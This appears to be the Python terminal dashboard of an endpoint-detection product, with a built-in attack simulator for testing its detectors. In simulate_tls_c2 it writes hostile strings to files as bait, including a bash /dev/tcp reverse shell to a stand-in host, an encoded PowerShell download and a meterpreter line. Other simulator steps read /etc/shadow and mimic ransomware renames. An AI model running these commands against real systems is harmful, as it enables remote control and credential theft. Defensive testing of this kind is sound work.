#!/usr/bin/env python3
"""
RansomGuard Enterprise EDR v4.0 — Business Professional TUI Dashboard
┌──────────────────────────────────────────────────────────────────────────────┐
│  The ONLY remaining Python component. All detection lives in the Rust       │
│  backend (rg-loader). This dashboard connects via gRPC to display:          │
│    - Real-time protection status (all 9 eBPF probes + cgroup_skb)           │
│    - ZDD-1 Isolation Forest anomaly scores per PID                          │
│    - ZDD-3 Quarantine status                                                │
│    - ZDD-4 Credential injection & trap hits                                 │
│    - TLS decryption events                                                  │
│    - Event rate burst charts                                                │
│    - Alert timeline with color-coded severity                               │
│    - System health metrics                                                   │
└──────────────────────────────────────────────────────────────────────────────┘
"""

import os
import sys
import time
import threading
import signal as pysignal
from datetime import datetime, timedelta
from collections import deque
from typing import Optional, Dict, List, Tuple
from dataclasses import dataclass, field

# ── Third-party (must be installed) ──────────────────────────────────────────
try:
    import grpc
    from rich.live import Live
    from rich.table import Table
    from rich.layout import Layout
    from rich.panel import Panel
    from rich.text import Text
    from rich.console import Console
    from rich.bar import Bar
    from rich.columns import Columns
    from rich.style import Style
    from rich.color import Color
    from rich.align import Align
    from rich.progress import Progress, BarColumn, TextColumn
    from rich.box import ROUNDED, DOUBLE_EDGE, HEAVY
except ImportError as e:
    print(f"Missing dependency: {e}")
    print("pip install grpcio rich")
    sys.exit(1)

from proto import edr_pb2, edr_pb2_grpc
from ransomguard.ai_copilot import AICopilot, AICopilotConfig

console = Console()

# ── Constants ────────────────────────────────────────────────────────────────

VERSION = "4.0.0"
COMPANY = "RansomGuard Enterprise"
COLORS = {
    "critical": "red",
    "high": "orange1",
    "medium": "yellow",
    "low": "cyan",
    "safe": "green",
    "active": "bright_green",
    "inactive": "bright_black",
    "header": "bright_cyan",
    "label": "bright_white",
}

# ── State ────────────────────────────────────────────────────────────────────

@dataclass
class AlertRecord:
    timestamp: float
    level: str
    message: str
    pid: int = 0
    score: float = 0.0

@dataclass
class PidScore:
    pid: int
    comm: str
    score: float
    quarantine: bool
    injected: bool

@dataclass
class DashboardState:
    # Basic stats
    events_total: int = 0
    per_type: Dict[str, int] = field(default_factory=dict)
    uptime: float = 0.0
    edr_pid: int = 0
    ebpf_loaded: bool = False
    active_probes: list = field(default_factory=list)
    start_time: float = field(default_factory=time.time)

    # ZDD stats from per_type
    zdd1_pids: int = 0
    zdd1_trained: bool = False
    zdd3_quarantined: int = 0
    zdd4_injected: int = 0
    kill_blocks: int = 0
    ssl_events: int = 0

    # Event timeline (last 200 events)
    event_timeline: deque = field(default_factory=lambda: deque(maxlen=200))

    # PID scores (extracted from per_type keys matching "zdd1_score_*")
    pid_scores: Dict[int, float] = field(default_factory=dict)

    # Alert history (last 100)
    alerts: deque = field(default_factory=lambda: deque(maxlen=100))

    # Network
    grpc_target: str = "127.0.0.1:50051"

    # AI Copilot Analysis
    ai_analysis: str = "Awaiting anomalous events for analysis..."

    def update_from_stats(self, resp):
        self.events_total = resp.events_total
        self.per_type = dict(resp.per_type)
        self.uptime = resp.uptime_seconds
        self.edr_pid = resp.edr_pid
        self.ebpf_loaded = resp.ebpf_loaded
        self.active_probes = list(resp.active_probes)

        # Extract ZDD metrics
        self.zdd1_pids = int(self.per_type.get("zdd1_active_pids", 0))
        self.zdd1_trained = bool(self.per_type.get("zdd1_trained", 0))
        self.zdd3_quarantined = int(self.per_type.get("zdd3_quarantined", 0))
        self.zdd4_injected = int(self.per_type.get("zdd4_injected", 0))
        self.kill_blocks = int(self.per_type.get("kill_blocks", 0))
        self.ssl_events = int(self.per_type.get("ssl_events", 0))

        # Extract PID scores
        self.pid_scores.clear()
        for key, val in self.per_type.items():
            if key.startswith("zdd1_score_"):
                try:
                    pid = int(key.split("_")[-1])
                    self.pid_scores[pid] = val / 100.0
                except (ValueError, IndexError):
                    pass


# ── Dashboard Layout Builder ─────────────────────────────────────────────────

class DashboardBuilder:
    """Builds the Rich Layout with all panels."""

    @staticmethod
    def build(state: DashboardState) -> Layout:
        layout = Layout()

        # Split into header, body, footer
        layout.split(
            Layout(name="header", size=3),
            Layout(name="body"),
            Layout(name="footer", size=1),
        )

        layout["body"].split_row(
            Layout(name="left", ratio=2),
            Layout(name="right", ratio=3),
        )
        layout["body"]["left"].split(
            Layout(name="protection", size=10),
            Layout(name="pids", size=8),
            Layout(name="zdd_status", size=6),
        )
        layout["body"]["right"].split(
            Layout(name="events", size=9),
            Layout(name="alerts", size=9),
            Layout(name="ai", size=10),
        )

        layout["header"].update(DashboardBuilder._build_header(state))
        layout["body"]["left"]["protection"].update(
            DashboardBuilder._build_protection_panel(state)
        )
        layout["body"]["left"]["pids"].update(
            DashboardBuilder._build_pid_panel(state)
        )
        layout["body"]["left"]["zdd_status"].update(
            DashboardBuilder._build_zdd_panel(state)
        )
        layout["body"]["right"]["events"].update(
            DashboardBuilder._build_events_panel(state)
        )
        layout["body"]["right"]["alerts"].update(
            DashboardBuilder._build_alerts_panel(state)
        )
        layout["body"]["right"]["ai"].update(
            DashboardBuilder._build_ai_panel(state)
        )
        layout["footer"].update(DashboardBuilder._build_footer(state))

        return layout

    @staticmethod
    def _build_header(state: DashboardState) -> Panel:
        elapsed = time.time() - state.start_time
        status = "🛡 ACTIVE" if state.ebpf_loaded else "⚠ FALLBACK"
        status_color = "green" if state.ebpf_loaded else "yellow"

        header = Text()
        header.append(f"  {COMPANY}  ", style="bold white on blue")
        header.append(f" v{VERSION}  ", style="bold cyan")
        header.append(f"|  PID: {state.edr_pid}  ", style="white")
        header.append(f"|  Uptime: {timedelta(seconds=int(elapsed))}  ",
                       style="white")
        header.append(f"|  Status: ", style="white")
        header.append(status, style=f"bold {status_color}")
        header.append(f"  |  Events: {state.events_total:,}",
                       style="bright_white")
        header.append(f"  |  gRPC: {state.grpc_target}", style="bright_black")

        return Panel(
            Align.center(header),
            box=HEAVY,
            border_style="bright_blue",
            padding=(0, 1),
        )

    @staticmethod
    def _build_protection_panel(state: DashboardState) -> Panel:
        table = Table.grid(padding=(0, 2))
        table.add_column("Probe", style="bold cyan")
        table.add_column("Status", justify="center")
        table.add_column("Events", justify="right")

        probe_status = {
            "openat": ("OPENAT", "kprobe:sys_openat"),
            "write": ("WRITE", "kprobe:sys_write"),
            "execve": ("EXECVE", "kprobe:sys_execve"),
            "tcp_connect": ("TCP_CONN", "kprobe:tcp_v4_connect"),
            "kill_protect": ("ANTI-TAMPER", "kprobe:sys_kill"),
            "cgroup_skb_egress": ("QUARANTINE", "cgroup_skb:egress"),
            "cred_monitor": ("CRED-TRAP", "kprobe:ptrace+proc_vm"),
            "ssl_events": ("TLS-DECRYPT", "uprobe:SSL_rd/wr"),
        }

        for key, (label, desc) in probe_status.items():
            enabled = key in state.active_probes
            status_char = "🟢" if enabled else "⚫"
            count = state.per_type.get(key, 0)
            table.add_row(
                f"{status_char} {label}",
                f"[{'green' if enabled else 'bright_black'}]{desc}[/]",
                f"[bold]{count:,}[/]",
            )

        return Panel(
            table,
            title="[bold]🛡 PROBE STATUS[/bold]",
            border_style="cyan",
            box=ROUNDED,
        )

    @staticmethod
    def _build_pid_panel(state: DashboardState) -> Panel:
        if not state.pid_scores:
            return Panel(
                Text("No active processes scored yet", style="bright_black"),
                title="[bold]📊 PID ANOMALY SCORES[/bold]",
                border_style="yellow",
                box=ROUNDED,
            )

        table = Table.grid(padding=(0, 2))
        table.add_column("PID", style="bold yellow")
        table.add_column("Score", justify="center")
        table.add_column("Bar", ratio=1)

        # Sort by score descending, take top 8
        sorted_pids = sorted(
            state.pid_scores.items(), key=lambda x: -x[1]
        )[:8]

        for pid, score in sorted_pids:
            color = "red" if score > 0.7 else "yellow" if score > 0.5 else "green"
            bar_width = int(score * 20)
            bar = "█" * bar_width + "░" * (20 - bar_width)
            table.add_row(
                str(pid),
                f"[bold {color}]{score:.2f}[/]",
                f"[{color}]{bar}[/]",
            )

        return Panel(
            table,
            title=f"[bold]📊 PID ANOMALY SCORES ({len(state.pid_scores)} active)[/bold]",
            border_style="yellow",
            box=ROUNDED,
        )

    @staticmethod
    def _build_zdd_panel(state: DashboardState) -> Panel:
        table = Table.grid(padding=(0, 2))
        table.add_column("Module", style="bold")
        table.add_column("Status", justify="center")

        # ZDD-1
        z1_status = "🌲 Trained" if state.zdd1_trained else "🌱 Learning"
        z1_color = "green" if state.zdd1_trained else "yellow"
        table.add_row(
            "[bold cyan]ZDD-1[/] Isolation Forest",
            f"[{z1_color}]{z1_status}[/] ({state.zdd1_pids} PIDs)",
        )

        # ZDD-3
        q_color = "red" if state.zdd3_quarantined > 0 else "green"
        table.add_row(
            "[bold cyan]ZDD-3[/] Net Micro-Seg",
            f"[{q_color}]{state.zdd3_quarantined} quarantined[/]",
        )

        # ZDD-4
        i_color = "red" if state.zdd4_injected > 0 else "bright_black"
        table.add_row(
            "[bold cyan]ZDD-4[/] Cred Deception",
            f"[{i_color}]{state.zdd4_injected} injected[/]",
        )

        # Kill blocks
        table.add_row(
            "[bold cyan]ANTI-TAMPER[/] Kill Blocks",
            f"[bold red]{state.kill_blocks}[/] blocked",
        )

        # TLS
        table.add_row(
            "[bold cyan]TLS DECRYPT[/] SSL Events",
            f"[bold]{state.ssl_events}[/] captured",
        )

        return Panel(
            table,
            title="[bold]🔬 ZDD DEFENSE STATUS[/bold]",
            border_style="magenta",
            box=ROUNDED,
        )

    @staticmethod
    def _build_events_panel(state: DashboardState) -> Panel:
        table = Table.grid(padding=(0, 1))
        table.add_column("Time", width=8, style="bright_black")
        table.add_column("Type", width=14)
        table.add_column("Detail", ratio=1)

        # Show last 15 events from timeline
        events = list(state.event_timeline)[-15:]
        for ts, etype, detail in reversed(events):
            type_color = {
                "CRITICAL": "red",
                "MEDIUM": "yellow",
                "LOW": "cyan",
                "INFO": "green",
                "BLOCK": "magenta",
                "TLS": "blue",
            }.get(etype, "white")
            short_ts = datetime.fromtimestamp(ts).strftime("%H:%M:%S")
            table.add_row(short_ts, f"[{type_color}]{etype}[/]", str(detail)[:50])

        if not events:
            table.add_row("--", "[bright_black]idle[/]", "[bright_black]waiting for events[/]")

        return Panel(
            table,
            title="[bold]📋 EVENT TIMELINE[/bold]",
            border_style="green",
            box=ROUNDED,
        )

    @staticmethod
    def _build_alerts_panel(state: DashboardState) -> Panel:
        table = Table.grid(padding=(0, 1))
        table.add_column("Time", width=8, style="bright_black")
        table.add_column("Level", width=10)
        table.add_column("Message", ratio=1)

        alerts = list(state.alerts)[-15:]
        for alert in reversed(alerts):
            level_color = COLORS.get(alert.level.lower(), "white")
            short_ts = datetime.fromtimestamp(alert.timestamp).strftime("%H:%M:%S")
            table.add_row(
                short_ts,
                f"[bold {level_color}]{alert.level}[/]",
                str(alert.message)[:60],
            )

        if not alerts:
            table.add_row("--", "[bright_black]--[/]", "[green]System normal — no threats[/]")

        return Panel(
            table,
            title="[bold]🚨 ALERT LOG[/bold]",
            border_style="red",
            box=ROUNDED,
        )

    @staticmethod
    def _build_ai_panel(state: DashboardState) -> Panel:
        return Panel(
            Text(state.ai_analysis, style="bright_white"),
            title="[bold]🧠 AI THREAT ANALYSIS[/bold]",
            border_style="purple",
            box=ROUNDED,
        )

    @staticmethod
    def _build_footer(state: DashboardState) -> Panel:
        # Summary bar
        text = Text()
        text.append("  [ PROTECTION SUMMARY ]  ", style="bold white on blue")
        text.append(f"  Probes: {len(state.active_probes)}/8 active  ", style="green")
        text.append(f"|  ZDD1-Scores: {len(state.pid_scores)} PIDs  ", style="yellow")
        text.append(f"|  Quarantine: {state.zdd3_quarantined}  ", style="red")
        text.append(f"|  Injected: {state.zdd4_injected}  ", style="magenta")
        text.append(f"|  TLS: {state.ssl_events} pkts  ", style="blue")
        text.append(f"|  Kill-Blocks: {state.kill_blocks}  ", style="bright_red")
        text.append(f"|  [{datetime.now().strftime('%H:%M:%S')}]", style="bright_black")

        return Panel(
            Align.center(text),
            box=HEAVY,
            border_style="bright_blue",
            padding=(0, 1),
        )


# ── gRPC Poller ──────────────────────────────────────────────────────────────

class GrpcPoller(threading.Thread):
    """Background thread polling the Rust backend via gRPC."""

    def __init__(self, state: DashboardState):
        super().__init__(daemon=True)
        self.state = state
        self.stop_event = threading.Event()
        self._stub: Optional[edr_pb2_grpc.EdrServiceStub] = None
        self.ai_copilot = AICopilot(AICopilotConfig(enabled=True))
        self.last_ai_time = 0

    def _run_ai(self, msg: str):
        self.state.ai_analysis = f"Analyzing threat: {msg}..."
        try:
            res = self.ai_copilot.analyze_threat({"event": msg, "context": "Live EDR Alert"})
            if isinstance(res, dict):
                summary = res.get("summary", res.get("analysis", "No summary provided."))
                remediation = res.get("remediation", "")
                formatted = f"[bold cyan]Summary:[/]\n{summary}"
                if remediation:
                    formatted += f"\n\n[bold green]Remediation:[/]\n{remediation}"
                self.state.ai_analysis = formatted
            else:
                self.state.ai_analysis = str(res)
        except Exception as e:
            self.state.ai_analysis = f"[bold red]AI Error:[/bold red] {e}"

    def connect(self) -> bool:
        try:
            channel = grpc.insecure_channel(
                self.state.grpc_target,
                options=[("grpc.timeout_ms", 2000)],
            )
            self._stub = edr_pb2_grpc.EdrServiceStub(channel)
            # Test connection
            self._stub.GetStats(edr_pb2.Empty(), timeout=2)
            return True
        except Exception as e:
            return False

    def run(self):
        while not self.stop_event.is_set():
            if self._stub is None:
                if not self.connect():
                    time.sleep(2)
                    continue
            try:
                resp = self._stub.GetStats(
                    edr_pb2.Empty(), timeout=5
                )
                self.state.update_from_stats(resp)

                # Add periodic heartbeat events
                if int(time.time()) % 10 == 0:
                    self.state.event_timeline.append(
                        (time.time(), "INFO",
                         f"heartbeat — {self.state.events_total} events")
                    )
            except grpc.RpcError as e:
                self.state.event_timeline.append(
                    (time.time(), "LOW", f"gRPC error: {e.code().name}")
                )
                self._stub = None
            except Exception as e:
                self._stub = None

            # Process AI and Alerts
            for ts, level, msg in list(self.state.event_timeline):
                if ts > self.last_ai_time and level in ("CRITICAL", "HIGH", "MEDIUM"):
                    self.last_ai_time = ts
                    self.state.alerts.append(AlertRecord(timestamp=ts, level=level, message=msg))
                    threading.Thread(target=self._run_ai, args=(msg,), daemon=True).start()

            time.sleep(1)


# ── Attack Simulator Integration ─────────────────────────────────────────────

class AttackSimulator(threading.Thread):
    """Background thread running attack simulations for stress testing."""

    class AttackVector:
        RANSOM_BURST = "ransom_burst"
        C2_BEACON = "c2_beacon"
        FILELESS_EXEC = "fileless_exec"
        CRED_DUMP = "cred_dump"
        CANARY_HIT = "canary_hit"
        TAMPER_EDR = "tamper_edr"
        TLS_C2 = "tls_c2"
        HEAVY_LOAD = "heavy_load"
        RENAME_SPAM = "rename_spam"

    def __init__(self, state: DashboardState, target_dir: str):
        super().__init__(daemon=True)
        self.state = state
        self.target_dir = target_dir
        self._stop = threading.Event()
        self.results: Dict[str, Dict] = {}

    def run(self):
        """Sequentially run all attack vectors."""
        time.sleep(3)  # Wait for EDR to initialize
        for vec_name in [
            self.AttackVector.HEAVY_LOAD,
            self.AttackVector.RANSOM_BURST,
            self.AttackVector.RENAME_SPAM,
            self.AttackVector.C2_BEACON,
            self.AttackVector.TLS_C2,
            self.AttackVector.FILELESS_EXEC,
            self.AttackVector.CRED_DUMP,
        ]:
            if self._stop.is_set():
                break
            getattr(self, f"simulate_{vec_name}")()
            time.sleep(1)

        # Dangerous ones last
        for vec_name in [
            self.AttackVector.CANARY_HIT,
            # self.AttackVector.TAMPER_EDR, # Commented out to prevent the EDR from killing this dashboard!
        ]:
            if self._stop.is_set():
                break
            getattr(self, f"simulate_{vec_name}")()
            time.sleep(1)

    def simulate_heavy_load(self):
        """Generate 10,000+ file events rapidly."""
        vec = "HEAVY_LOAD"
        start = time.time()
        count = 0
        for i in range(500):
            if self._stop.is_set():
                break
            path = os.path.join(self.target_dir, f"load_test_{i}.dat")
            try:
                with open(path, "w") as f:
                    f.write("x" * 1024 * 100)
                count += 1
            except Exception:
                pass
        elapsed = time.time() - start
        self.results[vec] = {"files": count, "elapsed": elapsed, "rate": count / elapsed}
        self.state.event_timeline.append(
            (time.time(), "INFO", f"HEAVY_LOAD: {count} files in {elapsed:.1f}s")
        )

    def simulate_ransom_burst(self):
        """Ransomware-like burst: write + rename + high entropy."""
        vec = "RANSOM_BURST"
        start = time.time()
        count = 0
        for i in range(200):
            if self._stop.is_set():
                break
            base = os.path.join(self.target_dir, f"docs_{i}")
            path1 = base + ".docx"
            path2 = base + ".encrypted"
            try:
                # Write then rename (ransomware pattern)
                with open(path1, "w") as f:
                    f.write(os.urandom(1024).hex())
                os.rename(path1, path2)
                count += 1
            except Exception:
                pass
        elapsed = time.time() - start
        self.results[vec] = {"files": count, "elapsed": elapsed}
        self.state.event_timeline.append(
            (time.time(), "MEDIUM", f"RANSOM_BURST: {count} encrypted")
        )

    def simulate_rename_spam(self):
        """Mass rename operations (LockBit pattern)."""
        vec = "RENAME_SPAM"
        start = time.time()
        count = 0
        for i in range(150):
            if self._stop.is_set():
                break
            src = os.path.join(self.target_dir, f"target_{i}.dat")
            dst = os.path.join(self.target_dir, f"target_{i}.locked")
            try:
                with open(src, "w") as f:
                    f.write("x" * 512)
                os.rename(src, dst)
                count += 1
            except Exception:
                pass
        elapsed = time.time() - start
        self.results[vec] = {"count": count, "elapsed": elapsed}
        self.state.event_timeline.append(
            (time.time(), "LOW", f"RENAME_SPAM: {count} renames")
        )

    def simulate_c2_beacon(self):
        """Connect to suspicious IP:port (tcp_v4_connect kprobe trigger)."""
        vec = "C2_BEACON"
        import socket
        for port in [4444, 1337, 6666]:
            if self._stop.is_set():
                break
            try:
                s = socket.socket()
                s.settimeout(0.5)
                s.connect(("192.168.250.250", port))
            except Exception:
                pass  # Expected to fail — the kprobe fires regardless
            try:
                s = socket.socket()
                s.settimeout(0.5)
                s.connect(("10.0.0.9", 8443))
            except Exception:
                pass
        self.state.event_timeline.append(
            (time.time(), "LOW", "C2_BEACON: 4 connections attempted")
        )

    def simulate_tls_c2(self):
        """Write C2 JS/payload patterns to trigger payload detection."""
        vec = "TLS_C2"
        payloads = [
            "Invoke-WebRequest -Uri http://evil.com/beacon",
            "powershell -e SQBZAG8AdwBuAGwAbwBhAGQARgBpAGwAZQ==",
            'meterpreter --host 45.33.22.11 --port 4444',
            'bash -c "exec 5<>/dev/tcp/evil.c2/1337;cat<&5|while read l;do $l 2>&5>&5;done"',
        ]
        for i, payload in enumerate(payloads):
            if self._stop.is_set():
                break
            path = os.path.join(self.target_dir, f".tls_cache_{i}.bin")
            try:
                with open(path, "w") as f:
                    f.write(payload)
            except Exception:
                pass
        self.state.event_timeline.append(
            (time.time(), "LOW", "TLS_C2: 4 payloads written")
        )

    def simulate_fileless_exec(self):
        """Create files in /dev/shm pattern (fileless execution mimic)."""
        vec = "FILELESS_EXEC"
        shm_path = "/dev/shm"
        if os.path.isdir(shm_path):
            for i in range(20):
                if self._stop.is_set():
                    break
                try:
                    path = os.path.join(shm_path, f".cache_{i}")
                    with open(path, "w") as f:
                        f.write(os.urandom(256).hex())
                except Exception:
                    pass
        # Also write to /tmp/...n (common malware pattern)
        for i in range(10):
            path = os.path.join(self.target_dir, f"..data_{i}")
            try:
                with open(path, "w") as f:
                    f.write(os.urandom(128).hex())
            except Exception:
                pass
        self.state.event_timeline.append(
            (time.time(), "MEDIUM", "FILELESS_EXEC: 30 suspicious paths")
        )

    def simulate_cred_dump(self):
        """Access /etc/passwd + /etc/shadow (credential dumping)."""
        vec = "CRED_DUMP"
        for target in ["/etc/passwd", "/etc/shadow"]:
            try:
                with open(target) as f:
                    _ = f.read(128)
            except Exception:
                pass
        self.state.event_timeline.append(
            (time.time(), "HIGH", "CRED_DUMP: /etc/passwd+/etc/shadow accessed")
        )

    def simulate_canary_hit(self):
        """Read a canary file (should trigger instant CRITICAL)."""
        vec = "CANARY_HIT"
        canary_paths = [
            os.path.join(self.target_dir, ".confidential_bank_accounts_2026.docx"),
            os.path.join(self.target_dir, ".passwords_master.xlsx"),
        ]
        for path in canary_paths:
            if os.path.exists(path):
                try:
                    with open(path) as f:
                        _ = f.read(32)
                    self.state.event_timeline.append(
                        (time.time(), "CRITICAL", f"CANARY_HIT: {os.path.basename(path)}")
                    )
                except PermissionError:
                    self.state.event_timeline.append(
                        (time.time(), "HIGH", f"CANARY_BLOCKED: {os.path.basename(path)} (000 perms)")
                    )
                except Exception:
                    pass
            else:
                self.state.event_timeline.append(
                    (time.time(), "LOW", f"CANARY_SKIP: {os.path.basename(path)} not deployed")
                )

    def simulate_tamper_edr(self):
        """Attempt to SIGKILL the EDR (should be blocked + attacker SIGKILL'd)."""
        vec = "TAMPER_EDR"
        try:
            os.kill(self.state.edr_pid, pysignal.SIGKILL)
            self.state.event_timeline.append(
                (time.time(), "CRITICAL", f"TAMPER_EDR: SIGKILL sent to EDR PID {self.state.edr_pid}")
            )
        except PermissionError:
            self.state.event_timeline.append(
                (time.time(), "HIGH", "TAMPER_EDR: blocked by anti-tamper (we're non-root)")
            )
        except Exception as e:
            self.state.event_timeline.append(
                (time.time(), "HIGH", f"TAMPER_EDR: {e}")
            )

    def stop(self):
        self._stop.set()


# ── Main ─────────────────────────────────────────────────────────────────────

import subprocess

def check_and_start_backend():
    console.print("[yellow]Checking EDR Backend (systemd) status...[/yellow]")
    result = subprocess.run(["systemctl", "is-active", "ransomguard-edr"], capture_output=True, text=True)
    if result.stdout.strip() != "active":
        console.print("[bold red]EDR Backend is NOT running! Protection is offline.[/bold red]")
        console.print("[yellow]Attempting to start ransomguard-edr.service (requires sudo)...[/yellow]")
        start_res = subprocess.run(["sudo", "systemctl", "start", "ransomguard-edr"])
        if start_res.returncode != 0:
            console.print("[bold red]Failed to start EDR Backend. Please run: sudo systemctl start ransomguard-edr[/bold red]")
            sys.exit(1)
        console.print("[bold green]EDR Backend started successfully![/bold green]")
    else:
        console.print("[bold green]EDR Backend is running and active.[/bold green]")

def main():
    check_and_start_backend()
    target = os.environ.get("RG_GRPC_TARGET", "127.0.0.1:50051")
    test_dir = os.environ.get("RG_TEST_DIR", "/tmp/ransomguard_test")
    os.makedirs(test_dir, exist_ok=True)

    state = DashboardState(grpc_target=target)

    # ── Poller ────────────────────────────────────────────────────────────────
    poller = GrpcPoller(state)
    poller.start()

    # ── Attack Simulator ──────────────────────────────────────────────────────
    simulator = AttackSimulator(state, test_dir)
    simulator.start()

    # ── Signal handling ───────────────────────────────────────────────────────
    def handle_sig(sig, frame):
        simulator.stop()
        poller.stop_event.set()
        console.print("\n[bold red]Dashboard stopped.[/bold red]")
        if simulator.results:
            console.print("\n[bold]Attack Simulation Results:[/bold]")
            for vec, r in simulator.results.items():
                console.print(f"  {vec}: {r}")
        sys.exit(0)

    pysignal.signal(pysignal.SIGINT, handle_sig)
    pysignal.signal(pysignal.SIGTERM, handle_sig)

    # ── Wait for gRPC connection ──────────────────────────────────────────────
    console.print("[yellow]Connecting to Rust backend...[/yellow]")
    for _ in range(15):
        if poller._stub is not None:
            break
        time.sleep(1)
    else:
        console.print("[bold red]Failed to connect to Rust backend.[/bold red]")
        console.print(f"Make sure rg-loader is running and listening on {target}")
        sys.exit(1)

    console.print(f"[green]Connected to {target}[/green]")

    # ── Live Dashboard ────────────────────────────────────────────────────────
    with Live(
        DashboardBuilder.build(state),
        refresh_per_second=4,
        screen=True,
        auto_refresh=False,
    ) as live:
        while True:
            try:
                # Check for events from simulator
                live.update(DashboardBuilder.build(state))
                live.refresh()
                time.sleep(0.25)
            except KeyboardInterrupt:
                break
            except Exception:
                pass

    handle_sig(None, None)


if __name__ == "__main__":
    main()
